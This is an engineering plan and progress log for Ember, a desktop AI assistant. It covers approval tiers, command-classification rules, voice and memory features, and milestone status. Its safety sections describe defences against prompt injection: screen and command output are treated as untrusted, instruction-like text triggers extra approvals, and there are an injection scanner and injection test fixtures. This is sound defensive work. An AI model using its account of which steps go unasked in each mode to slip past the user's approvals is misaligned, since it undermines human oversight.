| `ssh-el8` | `remote-el8`: the real bootstrap on glibc 2.28 (install, serve, commands, a headless desktop, a racing install) |
| `wayland-remote` | `remote-wayland`: reading and a tier-1 action in a headless mutter session; until it passes, Wayland remotes stay commands only (L5) |
| `wsl-windows` | `wsl` on WSL 1, Windows PowerShell commands under the job host (`commands-local`, `commands-flow-local`), Win32-OpenSSH through the framed stream (`ssh-windows`) |
| `wsl2-windows` | `wsl` on WSL 2 with a non-root default user, stopped at start (discovery never boots it; the runner's ladder) |
| `wslg-probe` | Artefacts only: what WSLg looks like on a hosted runner (RAIL windows, UIA tree, session buses) |
| `ssh-macos` | `commands-local` and `commands-flow-local` on macOS (zsh, BSD `script`, the `ps -E` sweep, Homebrew), and `remote-ssh` with a Mac as the remote (commands only), if the runner's sshd starts |

**Critical path:** M0 → M1.2 → M2.3 → M2.5 → M3.1 → M4.1 → M8.1 → M4.6 → M5.2 → M10.

---

## 5. Safety requirements (v1)

| Tier | Examples | Rule |
|---|---|---|
| Read | Look at screen, summarize, navigate within a granted app | Automatic |
| Reversible edit | Typing in an unsaved document, desk-only changes | Automatic, with a snapshot where possible |
| Confirm | Send, post, submit, share; delete or overwrite; system settings; installing; uploads; cross-app data moves; anything with the borrowed cursor; anything right after an injection warning | Click or key in Ember's confirmation UI, or a spoken "allow" or "yes" from anyone heard ("Not now" too; with Voice Match turned on, a yes only from the owner's verified voice; never over or in Ember's own voice, never "Always", never on a click-only card, which only a consent card is: a command card takes one while it shows whole, settled 2026-11-12 by the integrator on the owner's direction, the owner can overrule). By approval mode (§2 Approvals, 2026-11-12): in **Interactive**, the default, cross-app data moves, the borrowed cursor, a first step in an app, an OK on a message box whose only control is that OK and line breaks typed into a plain text editor's document (both allow-lists) are announced instead unless the step is risky in itself; everything else here still asks, and a task steered by screen text asks for all of it. In **Assisted** a step that would ask goes ahead, announced, when a lighter model's check finds it in the user's own words (spoken ones included), an off-task step and a steered task's too, and asks otherwise. In **Autopilot** nothing here asks but a command that would read or print secrets or outlive the kill switch, one whose effect Ember can't tell or that the user's own words rule out, one of the same kind of danger as a command they said no to earlier in the task, and what the organisation's policy or the user's own "ask every command" requires (§2 Approvals; settled 2026-11-12 and 2026-11-13 by the integrator on the owner's direction, the owner can overrule); every step is announced and audited. In every mode what the user said no to is refused when sent again or when it is recognisably the same thing done another way, and everything else that may be it asks (in Autopilot a step in an app is refused instead). Below Interactive (the organisation's policy) everything here asks |
| Never | Passwords, polkit/sudo, payment fields, CAPTCHAs, security settings | User takes over; capture paused. In Autopilot only, a password, card or secret field or an app's or a site's sign-in window may be filled from the vault, by Ember and never by the model (2026-11-12); the system's own authentication prompts (polkit and its agents, the keyring and gcr's prompter, pinentry, ssh-askpass, sudo, Windows' and macOS's credential prompts) stay never in every mode, Autopilot included (settled 2026-11-12 by the integrator on the owner's direction; the owner can overrule) |

Not in v1: asking before a new web domain or a download. In a browser the user let Ember act in, following a link,
typing an address and a Download button go unasked (uploads, sends and payments ask, and opening a downloaded program
from the file manager stays refused). The administrator's policy has no domain rules either (M8.7).

Also: screen, file and web content is untrusted data; the conductor only takes goals from you;
per-app grants; never-look list before capture; audit log; admin policy; local kill switch;
wake-word protections (second-stage check, self-mute, speaker-output rejection).
On Windows, remote surfaces (Remote Desktop and WSLg windows) are refused for every action and blacked out of
screenshots, because Ember can't tell what runs inside them (M11); with WSL on, a WSLg window Ember identifies is
treated as its Linux app (M12). Remote-desktop and virtual-machine viewers on Linux and macOS (Remmina, virt-manager,
GNOME Boxes, VNC and RDP viewers, Screen Sharing, UTM, Parallels, VMware, VirtualBox) are remote surfaces too.

Commands (M12) never go through a terminal of the user's: they run in Ember's own command window, where the user watches
and can stop them. Ordinary commands run at once; a program, or a tool's command, the classifier doesn't know asks (the
closed default, 2026-11-13, §2 Commands). Deleting or overwriting data, submitting or publishing, deleting from source
control or a service, secrets, privilege and system changes, download-and-run, outliving the kill switch and anything
the classifier can't read confidently ask, by a click or the approve chord on the card that shows the whole command, or
by a spoken yes while it shows whole (never "Always", never from a notification): before 2026-11-12 only the owner's
Voice Match-verified "Ember, allow", and from then on, as for any other question, anyone heard, or only the owner's
verified voice while Voice Match is on (settled 2026-11-12 by the integrator on the owner's direction; the owner can
overrule, §10). A dangerous command the user's own words asked for exactly runs after a 4 s announcement with Stop,
except secrets, download-and-run, outliving and unclear ones, which ask. As root or an administrator, or under "ask
every command", every command asks. In Assisted one the check finds in the user's own words runs after the same
announcement, but never one that would read or print secrets or outlive the kill switch, a program Ember doesn't know, a
command the user's own words rule out or hold back, nor what the organisation's policy or the user's own "ask every
command" requires. In Autopilot any one does, as root or an administrator too, but one that would read or print secrets
or outlive the kill switch, one Ember can't tell the effect of or that the user's own words rule out, one of the same
kind of danger as a command they said no to earlier in the task, and what the organisation's policy or the user's own
"ask every command" requires (settled 2026-11-12 and 2026-11-13, as above). Commands that would change Ember's own
policy, audit, sign-in, settings, install or processes, or drive Ember's windows, or that would type or run commands in
the user's own terminals or editors (tmux, screen, zellij, kitty's remote control), are refused in every mode. Output is
untrusted; output that reads like instructions makes every later command in the task ask (in Assisted the reviewer
checks them, and in Autopilot they are announced, 2026-11-12). On a computer reached over SSH every desktop step is
asked (announced in Autopilot, 2026-11-12), and the remote checks every step again under its own policy (its questions
announced in Autopilot, its admin policy kept in every mode).

---

## 6. Targets and release gates

| Metric | v1 target |
|---|---|
| Wake → listening earcon | < 300 ms (local) |
| Wake → first action | p50 < 3 s, p95 < 6 s |
| Kill switch → everything stopped | < 300 ms |
| User input → cursor borrow aborted | < 100 ms |
| AT-SPI focused-window read | < 300 ms |
| False wakes | < 0.5 per hour on office-noise corpus |
| Missed wakes | < 5 % |
| Idle listening CPU | < 5 % of one core |
| In-house task suite success (pass^3) | ≥ 70 % |
| Injection fixtures: out-of-scope actions | 0 |
| Tier-2 actions without confirmation | 0, measured in Interactive, the default and the eval's mode; a step Assisted's check cleared or Autopilot announced is audited with its mode (and Assisted's verdict) and isn't counted as unconfirmed (2026-11-12, settled by the integrator on the owner's direction; the owner can overrule) |

---

## 7. Open questions

| # | Question | Status |
|---|---|---|
| 1 | Who registers Ember's GitHub App (the "Sign in with GitHub" identity)? | **Resolved 2026-10-27: registered by the repository owner.** Its public client id, `Iv23liXa8A1wDXYg2jYw`, is built in (`app/main/agent/github-app.ts`), so the device flow is live in release builds; `EMBER_GITHUB_CLIENT_ID` overrides it and is no longer needed. |
| 2 | Copilot policy and data retention acceptable? | **Resolved 2026-10-15: yes.** |
| 3 | Bundling a natural-sounding offline voice (Piper is GPL-3.0; espeak-ng, used for pronunciation, is GPL-3.0; each voice model has its own license) | **Open, not blocking v1.** v1 uses the system speech-dispatcher (separate RHEL package, no bundling). Decide before adding neural TTS: is Ember going to stay open source? |
| 4 | Are target machines STIG-hardened (user namespaces off)? | **Unknown; handled both ways.** The RPM installs the setuid sandbox helper when namespaces are off (M9.2). Check with `sysctl user.max_user_namespaces` (0 = hardened). |
| 5 | Should "Always in this app" ever cover apps on a computer reached over SSH? (M12) | **Default: no.** Every step on a remote screen asks. |
| 6 | Should the model see a long command's output while it runs? (M12) | **Default: no.** It gets the output at the end, bounded. |
| 7 | Should users be able to approve a class of commands for a whole task? (M12) | **Default: no.** An approval covers the exact command, computer, folder and task. |
| 8 | Windows remote desktops through a per-connection scheduled task? (M12) | **Open.** Only after SX's endpoint-protection spike and the owner's yes (§9 item 8). |
| 9 | Should VNC and xrdp desktops on remotes be used? (M12, L21) | **Default: no.** Such remotes get commands only; the owner may decide otherwise. |

---

## 8. Risks

| Risk | Mitigation |
|---|---|
| Copilot runtime needs exactly GLIBC_2.28; an upstream bump breaks RHEL 8 | Pin SDK; symbol check in CI before any upgrade |
| Background AT-SPI actions vary by app (popups, combo boxes) | Router escalates to the desk; per-app tests in the suite |
| Screenshot cost under usage billing | Text first, small JPEGs, short worker sessions, usage meter |
| False wakes in open offices | Second-stage check; corpus measurement; trained openWakeWord model as upgrade |
| Overlay on non-compositing sessions (xrdp/VNC) | Handle-window fallback |
| Enterprise pushback on always-on mic and screen reading | Local-only audio, never-look list, admin policy, audit log, consent |

---

## 9. After v1 (ordered)

1. GNOME Wayland on RHEL 8/9 (Shell extension + Mutter RemoteDesktop/ScreenCast)
2. RHEL 10 (ESM extension, portal + libei, Xvfb desk)
3. Neural TTS (license review), speaker verification, screenshot OCR redaction, injection classifier
4. Desk under a separate Unix user; SDK sub-agent verifier inside workers
5. ~~macOS, then Windows~~: done as M11 (2026-10-22); what is left of it is item 7
6. ~~SSH~~: built as M12 (2026-10-22), with WSL and commands; what is left of it is item 8
7. Windows and macOS, after M11:
   - **Manual checks on real machines** (Windows 11 23H2 or later, Windows 10 22H2, macOS 14 and 15 on Apple silicon,
     macOS 13 or an Intel Mac when one is available). CI can't show these: `windows-2022` is Windows Server, runs
     as an administrator (its shell too), has one 1024×768 screen at 100 % and no Store apps, and the macOS
     runner's permissions come from its own processes. Items marked (runner) have no other evidence.
     1. A fresh install from the zip or the dmg on a clean account: the consent page, the macOS permission prompts and
        their fixes, `--doctor` (Windows through `ember-doctor.cmd`; macOS from Terminal and through `open -a`); a zip
        extracted by Explorer under a `RemoteSigned` policy shows "blocked" and **Unblock it** works; an account name
        with a space and a non-ASCII letter.
     2. All six shortcuts; one taken by another app; on Windows 11 with Xbox Game Bar and PowerToys (runner): which
        chords are taken, and no menu mode in Notepad or File Explorer after each chord.
     3. The ask box takes keys without activating Ember (TextEdit stays the active app) and hides on blur; on Windows
        it follows the ask chord to another virtual desktop (runner).
     4. Tier 1 in a background window (text, toggle, option, Save in a dialog; Explorer and Finder items selected,
        never opened); one paused UWP app leaves the others readable (runner).
     5. Tier 3: a German layout (é, ß, €), Cmd and Ctrl shortcuts, takeover by mouse and keyboard, the kill switch
        under 300 ms with a busy app, an elevated window refused (runner); macOS without Accessibility or Input
        Monitoring refused, QWERTZ `ctrl+shift+cmd+z` refused, a Japanese or Pinyin input source refuses typing
        but not `set_text`; a Python REPL from the Start menu counts as a terminal.
     6. Screenshots: a password field and a never-look window blacked out; none while UAC, SecurityAgent or the
        Accessibility prompt is up, or without Screen Recording; macOS 15's monthly capture alert; no cursor flicker
        and no bubble pixels on Windows.
     7. `open_app`: Calculator and Settings (runner), TextEdit and System Settings; terminals, the Run dialog and
        Spotlight refused; an app opened while Ember runs elevated starts non-elevated (runner); a Start Menu
        shortcut to a deleted program isn't offered.
     8. Dark mode both ways (Windows: no freeze while another app is busy).
     9. Start at login on and off (the Run value; Task Manager's Startup apps shows Ember with its icon; the macOS
        Login Items note; a copy that isn't in Applications shows the move note); a login start only greets.
     10. Voice: consent, the macOS microphone prompt, "Hey Ember", the "speaker rejection is Linux-only" copy.
     11. Sign-in through `gh` from winget or Homebrew with Ember started from the Start menu or Finder.
     12. Quit with a task running (menu and Cmd+Q ask first; the Dock quits); signing out during a task releases the
         keys, saves the settings and blocks nothing.
     13. Two monitors with different scaling, one left of the primary (runner): Ember follows across, the focus ring
         and masks line up, `at_point` on a 150 % monitor finds the control; the overlay is on every virtual desktop.
     14. Narrator, NVDA and VoiceOver (also with its caption panel hidden): answers and questions are spoken;
         reduced motion; Windows contrast themes keep the bubble readable and the overlay transparent.
     15. RHEL 8: the full el8 suite and the demo session, unchanged.
     16. macOS: overlay and handle over a full-screen Safari Space and on a second Space; Ember keeps its Dock icon
         and app menu; the user's app stays frontmost after Ember starts.
     17. macOS: install build N, grant the permissions, install build N+1 over it: the checks say "remove and add
         again", and doing so restores them.
     18. Windows: a full-screen game or a PowerPoint slide show with Ember running neither flickers nor leaves full
         screen.
   - **Signing and notarisation.** Ember.exe and the accessibility helper's script unsigned, Ember.app signed ad hoc
     (D8). Signing would stop SmartScreen and Gatekeeper asking, let the helper run where only signed scripts may,
     and keep macOS permissions across updates (an ad hoc signature is a new identity to macOS on every build).
   - **Follow-ups from the integration.** CI runs owed after the last fixes (`only: windows` for the terminal check
     through File Explorer's app ids, the doctor's failing exit code and the remote-surface rule, which no Windows
     run has included yet; `only: macos` for the Dock's window; then one full run); whether `CAPTUREBLT` is needed,
     measured on Windows 11; keep requiring Input Monitoring for the borrowed keyboard until a Mac with System
     Integrity Protection on shows key-state polling isn't gated by it (the runner's evidence came with SIP off); the
     Dock's other windows (Launchpad, stacks, several displays) on a real Mac; Electron's "non-activating panel"
     warning on macOS; policy follow-ups (terminals by bundle id on macOS, Gatekeeper's "Open", Console.app, programs
     and scripts opened from File Explorer, the Run dialog's match).
   - **Known gaps, by design for now.** Speaker-output rejection is Linux-only; Excel and Numbers grids; rich
     clipboard formats come back as text or HTML after a tier-3 paste (MIME types only until each OS's own formats
     are checked); MSIX apps with no Start Menu shortcut (new Teams, WhatsApp and others) can't be opened by name;
     Win+Alt+Space and Win+Alt+M collide with PowerToys and Xbox Game Bar (the "shortcut taken" path covers it; a
     letter change is one row of the table); the hover click-through race off Linux (a press within one 16 ms tick
     of reaching a bubble button); a full-screen game under the topmost overlay; remote viewers other than
     Windows' own clients (Hyper-V, VNC, TeamViewer, Citrix); the §6 gates are measured on Linux only (the eval is
     Linux-only); macOS 13, Intel Macs and Windows on Arm are best effort.
   - **Linux, noticed during the port (pre-existing):** with a keymap of several XKB groups, a task's key
     combination can land on the key that holds Ember's approval chord in another group (the grab looks the key up
     in group 1, a borrow types in the active group).
8. SSH, WSL and commands, after M12:
   - **SX (may slip; each sub-part starts with a spike that decides whether it ships).** (1) A masked live view of a
     Linux remote's screen (at most 1 frame a second, 1280 px) and the borrowed mouse there only while it is open,
     which lets tier 1 there follow the local confirmation rules (lifts L4). (2) Windows remotes: the agent on
     win-x64 with a PowerShell bootstrap and PowerShell commands (every command asks when the SSH token is elevated;
     the card says key logins have no DPAPI or network credentials), then a desktop helper per connection (an
     interactive scheduled task created and deleted per link, reached through a named pipe for the user's SID only):
     the endpoint-protection spike and the owner's yes first (§7 question 8). (3) A Mac's desktop through an Ember.app
     installed there (its TCC grants are lost on every update of an ad hoc-signed app).
   - **CI owed:** every `remote.yml` job (every package has merged; none has run, the list is under M12's table:
     `unit-matrix` on all three OSes, the commands, SSH, Wayland, WSL and macOS jobs), and the design's checks marked
     "verify" there: util-linux 2.32's and BSD
     `script`'s behaviour, Win32-OpenSSH's askpass from 8.4 and ProxyCommand without a shell, `ControlMaster=no` on
     Win32-OpenSSH, the framed stream binary-safe through `wsl.exe` (L22), interop children inside the job object,
     `wsl --list --running` never booting the VM, `RunOOBE`'s value name, a Wayland session's "text" desktop (L5),
     macOS `ps -E` for the sweep.
   - **Manual checks on real machines:** a Linux PC to a RHEL 8 GNOME/Xorg remote with the same user logged in (the
     notice, every step asked, a masked screenshot, locking the screen stops it, Stop on the notice, an `ssh -X`
     session's display never used, a VNC-only login gets commands only); the same with a Wayland session; a headless
     server (`df -h` runs at once, `sudo dnf install` asks and the password is typed in the command window, `rm -r
     build` after "delete the build folder" announces, `git push --force` after "push my branch" asks, a 10 s network
     blip doesn't stop a build, a pulled cable stops it within 20 s, a STIG host with fapolicyd gives the exec-denied
     message); a root login; Windows 11 with WSL 2 Ubuntu, systemd on and off (gedit identified, tier 1, menus not
     blacked out, a pinentry window and a GTK 4 password field masked at 150 %, xterm unidentified, gnome-terminal
     refused, `wsl --shutdown` not undone, which bus the apps use, WSL 1 commands only, VcXsrv refused); a Windows PC to
     a Linux remote (ssh-agent, Ember's password prompt with OpenSSH 8.4 or newer, the 8.1 message, a jump host, `ssh`
     in a WSL tab); a macOS PC to Linux and to a Mac (Homebrew tools, `~/Documents` with and without full disk access,
     a LAN host on macOS 15); commands on each OS (the ordinary list runs, the dangerous list asks, the announced
     examples, `xdotool` refused, a bidi override shown, instruction-like output making the next command ask); the
     user's own ssh in GNOME Terminal, Windows Terminal and Terminal.app; the policy matrix on each OS, and an older
     Ember locking down on the new keys.
   - **Needs from the Windows backend** before WSLg windows get the borrowed mouse (L7): a pointer check for RAIL
     windows that accepts only the target window or its owner chain, and a scancode text path for them.
   - **Later:** a root-owned remote package for hardened hosts (L24); a JPEG encoder on remotes (L16); approval
     fatigue on remotes and after output taint (every step or command asks), revisited with SX's view.

Native speech on Linux (docs/ASSISTANT.md 1.1; §2 "Voice" departure, 2026-11-03): sherpa-onnx's C API through koffi
(app/voice/capi.ts), from the release's own prebuilt libraries (GLIBC_2.17), is the default in the RPM and the
AppImage, with WebAssembly as the fallback. The progress table's "Native speech on Linux" row has the reasons and
the measurements.

Voice playback (§2 "TTS" corrected, 2026-11-02): the row said echo cancellation removes Ember's voice. That was
written for `speechSynthesis`; Ember's own voice now plays through Web Audio, which Chromium's echo cancellation is
documented not to cover. `EMBER_TTS_OUTPUT=element` (development builds) plays it through an `<audio>` element instead,
and scripts/voice/echo-check.mjs measures both. Which path ships, and whether barge-in without the wake word is safe,
waits for that measurement on real laptops.

Voice latency, recognition, a natural voice and a smaller footprint: docs/ASSISTANT.md has the measurements,
decisions and phases. Nothing in it is built yet.

Long-term memory, beyond the plan above: docs/MEMORY.md has the design and steps. Steps 1 (the core,
`app/main/memory/`) and 2 (remember, recall and forget in conversation, behind its own consent, off by default) are
built. **Built 2026-11-03** (branch `ember-improve/20261103-memory-learning`): steps 3 to 5 and "Getting to know
you". While memory is in force Ember extracts facts after conversation turns and finished tasks (a hardened one-shot
session with no tools per call, zod-checked JSON, at most one call per three turns or a minute, 12 an hour, 60 a
day; `user` only from the user's own words, `task` from results, instructions never kept), refines while idle
(consolidate, then one model pass, 6 a day, rewrites kept as closed facts), and asks at most one question a day
about a name recall keeps missing (a setting turns it off). "Tell Ember about you" (Settings › Memory and first
run's optional step) and "Ember, get to know me" keep the user's answers as `user` facts; "Ember learned: …" with
Undo shows in the conversation, and "forget that" works without a model turn. The note changed to say so:
`FEATURE_CONSENT_VERSION.memory` is 2. The kill switch has a `memory` part. The eval gained three memory tasks.

Ember's two bodies (docs/DESIGN.md "Two bodies"): background tasks live on their cards in the corner, with how they work, their
plan and a checked generative view of their result; the cursor's bubble is the conversation, guides and borrowing. Next:
a background task's questions on its card.

Reminders (the first bounded interjection, after docs/ASSISTANT.md phase 6): the conductor's `set_reminder`,
`list_reminders` and `cancel_reminder` (app/main/agent/reminders.ts). A reminder is set only from the user's own words
in that turn (`ownWords`, as memory), is due by a plain timer, is shown and said, and never starts anything. Reminders
are kept in memory only (nothing new on disk, so no consent change) and end when Ember quits or the user signs out;
keeping them across restarts needs consent: Routines (app/main/agent/routines.ts) add it as their own card
(`FEATURE_CONSENT_VERSION.routines`, off by default, admin key `features.routines`, off in LOCKDOWN). With them on,
reminders are kept in routines.json (0600) and missed ones are told at the next start, and the conductor gains
`save_routine`, `list_routines`, `run_routine` and `delete_routine`: a routine is saved only from the user's own words,
and running one starts its steps as ordinary requests, so the policy still asks before every risky step.

An audit of these conversation features (2026-11-02) tightened them: a routine's name and each of its steps must be
the user's words (a planted step can't ride along); `run_routine` needs the request to be the routine's name, in the
user's own words (never a step of a routine run before), `delete_routine` a delete word governing it, and
`cancel_reminder` a cancel word governing the reminder (never in a request to set one); the steps of a routine run in
a turn count as the user's words for that turn (its reminders, and the risky steps of its tasks, which get the usual
question), never as words for commands (a step's dangerous command asks), and at most one routine runs a turn; a
request that is a routine's name, or the names saved, reach the conductor in a `<routines>` line. The injection
scanner normalises text (NFKC, no format characters) and also scans list_windows' titles and the screen text a task starts or
is steered with. Kept reminders come back when Ember starts, and sign-out forgets routines and memory also while the
organisation has them off. "Status?" says a task waits for the user's answer or is stopping.

---

## 10. Progress

### Default speech voice: explicit owner override (2026-11-04)

After the UI/speech review, the owner explicitly chose Kitten Nano 0.8 FP32 as Ember's default and asked to remove
Piper from the production voice path. This supersedes the earlier §2/Piper decision and the optional-Kitten choice
recorded below. The pinned Kitten archive is the `tts` entry in `VOICE_MODELS`, so preparation and packaged models
use the same default. The standard model set is 138,478,723 bytes (about 138.5 MB); Kitten itself is 63,815,222 bytes.
Optional Kokoro remains a separate explicit choice. Its failure falls back to Kitten; unsupported, failed or
too-slow default neural speech uses a local system voice. WebAssembly recognition remains supported, with no neural
speech on that backend. Native synthesis keeps the measured 0.5 real-time-factor gate and one-thread Kitten policy.

Historical Piper benchmark rows and synthetic Amy/Ryan recognition fixtures remain historical/test-only evidence;
they no longer define the shipped default. Transitive sherpa/eSpeak/piper-phonemize licence notices remain required.
This is a user-selected default change, not a new claim of measured listening preference, and does not bump a
version or publish a release. Audio handling, consent and action authority are unchanged.

### UI, accessibility and speech follow-up (2026-11-04)

The owner authorised the entire UI review and its implementation. Home now provides an inline transient
conversation composer, explicit edit/send and scoped Stop, searchable full retained answers, Projects as a separate
work destination, selectable settings results, stable searchable memory controls, and an inspectable reminder list.
Ask has a visible Send action and measured wrapping controls. Approvals activate on release inside a stable target;
Open approval opens the exact live main-owned question without passive focus stealing or new action authority.
Task result reading leases and More time keep decisions/results available. The desk adds explicit bounded inert
accessibility text with existing secret, consent, lock and action-ID protection; interactive semantic takeover is
not claimed. Export remains a separate user-selected local action and cannot bypass reviewed patch application.

Literal dictated repeats/numbers are retained while whole-sentence model-loop recovery stays enabled. Neural
speech releases after two idle minutes. Optional Kitten Nano 0.8 FP32 uses the pinned native runtime, explicit
model/download choice, measured speed gate and Piper fallback; Piper and existing Kokoro defaults are preserved.
Audio remains local and transient. See docs/DESIGN.md, docs/ASSISTANT.md and the UI review for exact acceptance
coverage; native assistive-technology, physical microphone and listening-quality checks remain separate gates.


Task orchestration review (2026-11-03, M2/M4.1): retries retain accepted steering and restrictions with the original
target binding; concurrent memory recall cannot reorder dispatched requests. Turns correlate against the exact sent
prompt, retaining their user/command words and voice provenance; unmatched messages cannot start or steer tasks.

Privacy review (2026-11-03): provider keyring operations are invalidated on removal, sign-out and settings changes;
live memory consent and pending-recall invalidation apply within existing turns, with speech provenance retained.

| Milestone | Status | Notes |
|---|---|---|
| Speech-output recovery (M9 voice) | **Built 2026-11-03** (branch `ember-improve/20261103-speech-recovery`) | Synthesis failure and process exit recover only the producer-reported ungenerated suffix after scheduled PCM drains. Remaining and later replies use local system speech for this session; hush/replacement cancels delayed recovery. No matching local voice: wait briefly for loading, then show a clear warning, never invoke an unrestricted default. Control-flow regressions cover pre-audio/partial failures, queued IDs, cancellation and late voice loading; real device/audio quality still needs platform testing. |
| M0 Foundations | **Done 2026-10-15** | Electron **44.5.0** and npm **11.6.2** pinned (npm 10 crashes on the test tools). App starts and hands over to a running instance on Oracle Linux 8.4 as a normal user with the Chromium sandbox on. The EL8 native-rebuild path (M0.4) is exercised in CI; it could not complete in the development sandbox because `www.electronjs.org` (Electron headers) is blocked there. |
| M1 Ember on screen | **Done 2026-10-15** (PR #2) | Per-display transparent overlays with click-through and hover-to-click; follow spring in the main process; picker in the home window; corner handle with menu; opaque handle card when there is no compositor. Cursor position comes from `XQueryPointer` (koffi) because Electron's `getCursorScreenPoint()` returns stale positions on X11 after the pointer jumps. Ember holds still while it waits for a decision, so its buttons can be clicked. Spellchecker dictionary downloads are blocked (`setSpellCheckerLanguages([])`). |
| M2 Brain | **Done 2026-10-15** (PR #3) | Conductor on `@github/copilot-sdk` 1.0.21 (`mode: "empty"`, no built-in tools or agents, live tool list verified; fails closed). Resumes its conversation by session id. Reasoning, intent, answers and tool steps stream into the bubble. Sign-in: stored token (safeStorage, not written without a keyring) → `COPILOT_GITHUB_TOKEN`/`GH_TOKEN`/`GITHUB_TOKEN` → `gh auth token`; device flow through Ember's GitHub App, registered 2026-10-27, whose client id `Iv23liXa8A1wDXYg2jYw` is built in (`EMBER_GITHUB_CLIENT_ID` overrides it). Models chosen from `listModels()` (fast conductor, vision worker). ask box on Ctrl+Alt+Space; Stop in the handle menu; token usage in settings. Integration tests run the real runtime against an offline mock model (`test/mock-llm`). Not yet tested against real Copilot models (no GitHub account in the build environment). |
| M3 Perception | **Done 2026-10-15** (PR #4) | Python AT-SPI sidecar (`sidecar/atspi`, Python 3.6+, JSON-RPC over stdio) reads the focused window in about 20 ms (GTK3 bench, mousepad; 15 ms on Oracle Linux 8.4's Python 3.6.8). It skips hidden nodes and never reads password text, and unnamed controls borrow the label to their left. The focused window comes from `_NET_ACTIVE_WINDOW`/`_NET_WM_PID` through koffi. **Capture uses X11 `XGetImage`, not `desktopCapturer`** (about 10 ms for a full 1280×800 screen, no portal or permission prompt). Ember's overlay and handle go transparent during the capture, never-look windows are blacked out, and images are JPEG ≤ 1280 px with a scale record. Set-of-marks is drawn with sharp (prebuilt, glibc 2.17/2.28). `describe_screen` (conductor, text only, wrapped as untrusted `<screen>` content) is live. `perceive` (elements with bounds + optional marked image) is ready for M4 workers. The setup check offers a one-click "Turn on" for `toolkit-accessibility`. Deferred: launch recipes for Electron/Qt/Java apps (M4/M6, when Ember starts apps) and the two-monitor check (needs a second display). koffi's `view()` aborts Electron (V8 memory cage), so native memory is copied with `decode()`; a lint rule enforces this. |
| M4 Hands (part 1: tiers 0 and 1) | **In review** (PR #5) | **TaskManager** (plain TypeScript): two tasks run at once and the rest queue. Window leases stop two tasks acting in one window at once. Stop cancels everything. Finished worker sessions are deleted after 10 minutes, and results reach the conductor with the user's next message. **Workers** are hardened Copilot sessions with typed tools: `perceive_window` (text, plus a marked image when the model has vision), `list_windows`, `switch_window`, `click`, `toggle`, `type_text`, `choose_option`, `set_value`, `change_setting`, `open_app`, `report_progress` and `finish_task`. **Tier 1** runs in the sidecar (AT-SPI Action / EditableText / Value / Selection, re-read afterwards to verify) and never touches the cursor. **Tier 0** covers six comfort settings through gsettings, with a fallback for GNOME 3.32 (RHEL 8), plus launching apps from `.desktop` files. **Policy (M8.1 core, M8.2, M8.3 partly, M8.6 partly):** every action is decided in code. Ember asks before its first action in a new app ("Allow" / "Always in app" / "Not now"); risky buttons (send, delete, pay…) are always confirmed. Password, payment and terminal fields, authentication windows and never-look apps are refused, and runaway tasks are rate-limited. Questions are built from the structured action and answered only by a click in Ember's bubble, or on the corner card when there is no compositor. Every decision and action goes to an append-only audit log (`~/.config/ember/audit/`, 30 days). **Visible work (M4.7):** Ember flies beside the control it is touching, the control glows, and a task card shows progress. Verified against a real GTK3 window, including the refusals. **Next (part 2):** tier 3 cursor borrow (M4.5) with `press_keys` / `scroll`, and the ActionRouter escalating to it. |
| M4 Hands (part 2: tier 3) | **In review** (PR #6) | **Cursor borrow (M4.5):** XTest through koffi (libXtst, no native module). Ember asks every time ("Borrow your mouse to click…?"), waits until the user has been still for 1.5 s (shorter than the planned 3 s, because the user has just clicked Allow), and remembers the pointer and active window. It glides the pointer visibly (Ember rides along) and its own windows stop taking clicks; the status line reads "Using your mouse: move it to take over". Afterwards the pointer and focus go back. Every step checks the pointer position and the keyboard state (`XQueryKeymap`), so moving the mouse or pressing a key hands control back at once: measured **0.3–3 ms** (target < 100 ms). Ember never moves the pointer again after a takeover, and never leaves keys held. **Router (M4.2):** when tier 1 reports `background_unavailable` (click, toggle, text), the worker escalates to tier 3 with the user's OK; the escalation is logged. New worker tools: `press_keys` (refused while a password field has focus) and `scroll`. Works without a window manager (window-tree search and `XSetInputFocus`), which is how CI runs. Also fixed two races that could lose a click on a question; the fix was ported to PR #5. |
| M5 Voice | **In review** (PR #7) | All on this computer: sherpa-onnx **WASM** 1.13.8 (the native addon needs glibc 2.32) in an Electron utility process. A hidden mic window captures audio with echo cancellation; gain control and noise suppression are **off** because they distorted speech enough to miss the wake word. An AudioWorklet produces 16 kHz frames, sent over a MessagePort. **Wake and kill:** keyword spotting for "hey ember", "ok ember" and "ember stop" (3.3M zipformer, BPE-tokenized). **Second-stage check (M5.2):** the spotter can't reliably tell "Hey Amber" from "Hey Ember", so each wake is checked by transcribing it, and clear near-misses (Amber, remember, September…) are rejected. **Changed from the plan:** instead of streaming ASR, Silero VAD finds the end of the request and **Moonshine tiny (offline)** transcribes it in 0.1–0.3 s, accurate and punctuated. The streaming zipformer dropped the first ~0.5–1.5 s of every utterance in WASM. A 1.6 s pre-roll makes one-breath "Hey Ember, do X" work. **Conversation (M5.3):** an 8 s follow-up window after a spoken request, no wake word needed; "Ember, stop" aborts everything locally. **TTS (M5.4):** `speechSynthesis` when "Speak replies" is on; while Ember speaks, "Hey Ember" (one its speakers didn't say) makes it stop talking and listen, and "Hey Ember, stop" stops everything. **Speaker rejection (M5.5):** a second spotter on the PulseAudio monitor (`parec`); a wake heard from the speakers within ±300 ms is ignored. **Indicators and mute (M5.6):** a mic dot on the handle (waiting / hearing / muted). Ctrl+Alt+M closes the stream, which releases the mic. Consent is required before the mic ever opens. Models (Apache-2.0 / MIT, about 120 MB) download on first use, pinned by SHA-256. **Measured (M5.7):** idle CPU **4.5–5 %** of one 2.1 GHz core while hearing sound; it drops to near zero in silence because spotting pauses after 0.5 s of quiet. Real-model tests cover wake, wake-pause-request, stop, follow-up, speaker rejection and no wake on "Hey Amber", "remember" or ordinary speech. **Not yet measured:** false wakes per hour on a real office-noise corpus and missed-wake rate on real voices (needs recordings from real microphones; M10). |
